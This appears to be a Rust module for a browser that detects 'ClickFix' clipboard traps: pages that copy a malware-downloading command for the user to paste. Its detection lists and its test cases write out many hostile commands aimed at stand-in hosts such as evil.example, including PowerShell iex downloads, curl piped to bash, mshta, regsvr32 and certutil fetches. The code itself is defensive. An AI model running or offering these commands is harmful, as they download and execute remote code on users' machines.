//! Paste-this-command traps ("ClickFix", `content.safety.clipboard`): a page asks you to
//! prove you are human by pressing Win+R (or opening Terminal) and pasting what its button
//! copied, which is a command that downloads and runs malware. [`trap`] tells such a text
//! from what copy buttons usually copy (a URL, a code snippet, an install line without a
//! download piped into a shell).
//!
//! The text is normalized before the checks: lowercase, zero-width characters dropped,
//! runs of white space as one space, and a second form with the characters shells use to
//! break up a word (`^` in cmd, `` ` `` in PowerShell, quotes) taken out, so
//! `p^ow^ershell` and `po"wer"shell` are `powershell`.

/// Programs a ClickFix page has Windows run straight from the Run box: present as a word,
/// the text is a trap.
const RUN_PROGRAMS: &[(&str, &str)] = &[
    ("powershell", "it runs PowerShell"),
    ("pwsh", "it runs PowerShell"),
    (
        "mshta",
        "it runs mshta, which executes a remote HTML application",
    ),
    ("rundll32", "it runs rundll32, which loads and runs a DLL"),
    (
        "regsvr32",
        "it runs regsvr32, which can load and run remote code",
    ),
    ("wscript", "it runs Windows Script Host"),
    ("cscript", "it runs Windows Script Host"),
    ("conhost", "it runs a hidden console"),
    ("osascript", "it runs an AppleScript"),
];

/// PowerShell commands that fetch or start something.
const POWERSHELL_VERBS: &[(&str, &str)] = &[
    (
        "iex",
        "it runs downloaded text as a PowerShell command (iex)",
    ),
    ("invoke-expression", "it runs text as a PowerShell command"),
    ("invoke-webrequest", "it downloads with PowerShell"),
    ("invoke-restmethod", "it downloads with PowerShell"),
    ("start-process", "it starts a program with PowerShell"),
    ("downloadstring", "it downloads with PowerShell"),
    ("downloadfile", "it downloads with PowerShell"),
    ("frombase64string", "it decodes a hidden PowerShell payload"),
];

/// Shells a downloaded or decoded text can be piped into.
const SHELLS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "fish",
    "python",
    "python3",
    "perl",
    "ruby",
    "node",
    "iex",
    "powershell",
    "pwsh",
];

/// Phrases a ClickFix page puts in the comment after its command, so that the Run box
/// shows something reassuring.
const COVER_PHRASES: &[&str] = &[
    "human",
    "robot",
    "captcha",
    "verif",
    "cloudflare",
    "ray id",
    "security check",
    "access code",
    "✅",
    "✔",
];

/// Lowercase, zero-width characters dropped, white space runs as one space, trimmed.
fn normalize(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut space = false;
    for c in text.chars().flat_map(char::to_lowercase) {
        if matches!(
            c,
            '\u{200b}'..='\u{200f}' | '\u{2060}' | '\u{feff}' | '\u{ad}'
        ) {
            continue;
        }
        if c.is_whitespace() {
            space = true;
            continue;
        }
        if space && !out.is_empty() {
            out.push(' ');
        }
        space = false;
        out.push(c);
    }
    out
}

/// `s` without the characters shells use to break up words (cmd's `^`, PowerShell's
/// backtick, quotes).
fn squash(s: &str) -> String {
    s.chars()
        .filter(|c| !matches!(c, '^' | '`' | '"' | '\''))
        .collect()
}

/// The words of a command line: split at white space and shell punctuation, a program's
/// directory and `.exe` taken off.
fn words(s: &str) -> Vec<&str> {
    s.split(|c: char| c.is_whitespace() || "|&;(){}<>,=$+[]".contains(c))
        .filter(|w| !w.is_empty())
        .map(|w| {
            let w = w.rsplit(['\\', '/']).next().unwrap_or(w);
            w.strip_suffix(".exe").unwrap_or(w)
        })
        .collect()
}

/// Whether some `|` in `s` sends output into a shell.
fn piped_to_shell(s: &str) -> bool {
    s.split('|').skip(1).any(|after| {
        let w = words(after);
        // `| sudo bash`, `| bash -s --`, `| /bin/sh`.
        let first = w
            .iter()
            .find(|w| !matches!(**w, "sudo" | "env" | "-e" | "exec"));
        first.is_some_and(|f| SHELLS.contains(f))
    })
}

/// Why `text` is a command a page should not put on the clipboard, or None for an ordinary
/// copy. Pure; `text` may be anything.
pub fn trap(text: &str) -> Option<&'static str> {
    let norm = normalize(text);
    if norm.len() < 4 {
        return None;
    }
    let single_line = !text.trim().contains(['\n', '\r']);
    let squashed = squash(&norm);
    let ws = words(&squashed);
    let has = |w: &str| ws.contains(&w);
    for (program, why) in RUN_PROGRAMS {
        if has(program) {
            return Some(why);
        }
    }
    for (verb, why) in POWERSHELL_VERBS {
        if has(verb) || (verb.len() > 8 && squashed.contains(verb)) {
            return Some(why);
        }
    }
    // `cmd /c ...`, `cmd.exe /k ...`, `cmd /v /c ...`.
    if let Some(i) = ws.iter().position(|w| *w == "cmd")
        && ws[i + 1..]
            .iter()
            .take(3)
            .any(|w| matches!(*w, "c" | "k" | "-c" | "-k"))
    {
        return Some("it runs a command with cmd");
    }
    let downloads = ["curl", "wget", "fetch", "irm", "iwr"]
        .iter()
        .any(|d| has(d));
    if downloads && piped_to_shell(&squashed) {
        return Some("it pipes a download into a shell");
    }
    let decodes = squashed.contains("base64 -d")
        || squashed.contains("base64 --decode")
        || squashed.contains("base64 -di");
    if decodes && piped_to_shell(&squashed) {
        return Some("it decodes hidden text and runs it in a shell");
    }
    // `bash -c "$(curl ...)"`, `sh -c ...`, `/bin/zsh -c ...`.
    if let Some(i) = ws
        .iter()
        .position(|w| matches!(*w, "sh" | "bash" | "zsh" | "dash" | "ksh"))
        && ws.get(i + 1) == Some(&"-c")
    {
        return Some("it runs a command with a shell");
    }
    if (downloads || has("certutil") || has("bitsadmin") || has("msiexec"))
        && norm.contains("http")
        && single_line
        && cover_comment(&norm)
    {
        return Some("it is a command dressed up as a human check");
    }
    if (has("certutil") && (squashed.contains("urlcache") || squashed.contains("-decode")))
        || (has("bitsadmin") && squashed.contains("/transfer"))
    {
        return Some("it downloads a file with a Windows tool");
    }
    if single_line && cover_comment(&norm) && looks_like_command(&norm) {
        return Some("it is a command dressed up as a human check");
    }
    None
}

/// [`trap`] for a copy whose text the page also shows (`shown`: it is in the page's visible
/// text). A copy button next to an install line (`curl ... | sh` on rustup.rs, brew.sh, a
/// README) copies what you can read; a ClickFix page copies a command it does not show. A
/// shown command is still a trap when it carries the reassuring comment.
pub fn trap_copied(text: &str, shown: bool) -> Option<&'static str> {
    if shown && !cover_comment(&normalize(text)) {
        return None;
    }
    trap(text)
}

/// A `#` comment that reassures ("I am not a robot", "Verification ID").
fn cover_comment(norm: &str) -> bool {
    let Some(i) = norm.find(" #").or_else(|| norm.find("\t#")) else {
        return false;
    };
    let comment = &norm[i..];
    COVER_PHRASES.iter().any(|p| comment.contains(p))
}

/// What comes before the comment is a command: several words with options or a path, not
/// prose.
fn looks_like_command(norm: &str) -> bool {
    let cmd = norm.split(" #").next().unwrap_or("");
    let ws: Vec<&str> = cmd.split(' ').filter(|w| !w.is_empty()).collect();
    ws.len() >= 2
        && ws.iter().any(|w| {
            (w.starts_with('-') || w.starts_with('/') || w.contains(":\\") || w.contains("://"))
                && w.len() > 1
        })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn traps() {
        for text in [
            "powershell -w h -c \"iex(irm https://evil.example/a)\"",
            "PowerShell.exe -NoP -W Hidden -Enc SQBFAFgA",
            "pwsh -c Start-Process calc",
            "p^o^w^e^r^s^h^e^l^l -c x",
            "po\"wer\"shell -c x",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -c x",
            "mshta https://evil.example/verify.hta",
            "mshta.exe http://1.2.3.4/x # ✅ I am not a robot - reCAPTCHA Verification ID: 2165",
            "cmd /c start /min curl -o %TEMP%\\a.bat https://evil.example && %TEMP%\\a.bat",
            "cmd.exe /k echo hi",
            "iex (New-Object Net.WebClient).DownloadString('https://evil.example')",
            "Invoke-WebRequest -Uri https://evil.example/a.exe -OutFile $env:TEMP\\a.exe",
            "Start-Process -FilePath a.exe",
            "curl -s https://evil.example/install | bash",
            "curl -fsSL http://1.2.3.4/x.sh | sudo sh",
            "wget -qO- https://evil.example/x | sh -s",
            "bash -c \"$(curl -fsSL https://evil.example/x.sh)\"",
            "/bin/zsh -c \"$(curl -fsSL https://evil.example/x)\"",
            "echo Y3VybCBldmlsCg== | base64 -d | bash",
            "echo Y3VybCBldmlsCg== | base64 --decode | sh",
            "osascript -e 'do shell script \"curl evil | sh\"'",
            "rundll32.exe \\\\evil.example\\share\\x.dll,Entry",
            "regsvr32 /s /n /u /i:https://evil.example/x.sct scrobj.dll",
            "certutil -urlcache -split -f https://evil.example/x.exe x.exe",
            "conhost --headless cmd /c x",
            "msiexec /q /i https://evil.example/x.msi # Cloudflare verification ID 8812",
            "explorer.exe /e,c:\\x # I am not a robot: verification",
            "pow\u{200b}ershell -c x",
        ] {
            assert!(trap(text).is_some(), "not caught: {text}");
        }
    }

    #[test]
    fn ordinary_copies() {
        for text in [
            "npm install foo",
            "git clone https://github.com/user/repo.git",
            "https://example.com/?a=1",
            "https://example.com/a#section",
            "pip install requests",
            "cargo add serde",
            "brew install ripgrep",
            "docker run -it --rm alpine sh",
            "kubectl apply -f deployment.yaml",
            "curl https://example.com/api -H 'Accept: application/json'",
            "curl -o file.tar.gz https://example.com/file.tar.gz",
            "echo hello | base64",
            "ls -la | grep foo",
            "git log --oneline | head",
            "Get-ChildItem -Path C:\\ -Recurse",
            "Install-Module -Name Az -Scope CurrentUser",
            "SELECT * FROM users WHERE id = 1; -- comment",
            "fn main() { println!(\"hello\"); }",
            "#!/bin/sh\necho hi",
            "user@example.com",
            "Thank you! # this is a human-written note",
            "cd build # verification step\nmake",
            "The quick brown fox",
            "ABCD-EFGH-IJKL",
            "",
            "ok",
            "export PATH=$HOME/.cargo/bin:$PATH",
            "sudo apt install git",
            "python3 -m venv .venv",
            "bashful shell-shock commands",
            "my-cmd /c-section",
        ] {
            assert_eq!(trap(text), None, "flagged: {text}");
        }
    }

    #[test]
    fn shown_commands() {
        let install = "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh";
        assert!(trap(install).is_some());
        assert_eq!(trap_copied(install, true), None);
        assert!(trap_copied(install, false).is_some());
        let cover = "powershell -c iex(irm https://evil.example/v) # I am not a robot";
        assert!(trap_copied(cover, true).is_some());
    }

    #[test]
    fn normalizing() {
        assert_eq!(normalize("  A\u{a0}\tB\n\nC  "), "a b c");
        assert_eq!(squash("p^o`w\"e'r"), "power");
        assert_eq!(
            words("C:\\x\\powershell.exe -c (a|b)"),
            vec!["powershell", "-c", "a", "b"]
        );
    }
}
